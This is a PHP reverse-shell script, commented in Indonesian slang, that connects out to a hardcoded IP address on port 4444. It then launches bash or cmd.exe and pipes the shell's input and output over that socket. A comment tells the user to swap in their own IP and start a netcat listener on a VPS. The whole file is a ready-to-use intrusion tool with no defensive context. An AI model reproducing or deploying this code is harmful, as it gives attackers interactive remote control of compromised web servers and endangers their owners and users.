<?php
// ganti ip lu bro, terus pastikan port nya sama VPS (nc -lvnp 4444) jangan kek orang bodoh kau wkwkkwkw
$ip = '5.189.166.254';
$port = 4444;

ignore_user_abort(true); 
set_time_limit(0);       

$sock = @fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
    die("[-] fsockopen gagal: $errstr ($errno)\n");
}

$descriptors = [
    0 => ['pipe', 'r'],
    1 => ['pipe', 'w'],
    2 => ['pipe', 'w'],
];

$cmd = strtoupper(substr(PHP_OS, 0, 3)) === 'WIN' ? 'cmd.exe' : '/bin/bash -i';
$process = @proc_open($cmd, $descriptors, $pipes);

if (!is_resource($process)) {
    fclose($sock);
    die("[-] proc_open gagal - kemungkinan exec/proc_open di-disable di php.ini (cek: php -i | grep disable_functions)\n");
}

stream_set_blocking($pipes[1], false);
stream_set_blocking($pipes[2], false);
stream_set_blocking($sock, false);

while (true) {
    $status = proc_get_status($process);
    if (feof($sock) || !$status['running']) {
        break;
    }

    $read = [$sock, $pipes[1], $pipes[2]];
    $write = null;
    $except = null;

    if (@stream_select($read, $write, $except, 1) === false) {
        break;
    }

    foreach ($read as $stream) {
        if ($stream === $sock) {
            $input = fread($sock, 4096);
            if ($input !== false && $input !== '') {
                fwrite($pipes[0], $input);
                fflush($pipes[0]);
            }
        } elseif ($stream === $pipes[1]) {
            $output = fread($pipes[1], 4096);
            if ($output !== false && $output !== '') {
                fwrite($sock, $output);
            }
        } elseif ($stream === $pipes[2]) {
            $error = fread($pipes[2], 4096);
            if ($error !== false && $error !== '') {
                fwrite($sock, $error);
            }
        }
    }
}

fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);
fclose($sock);
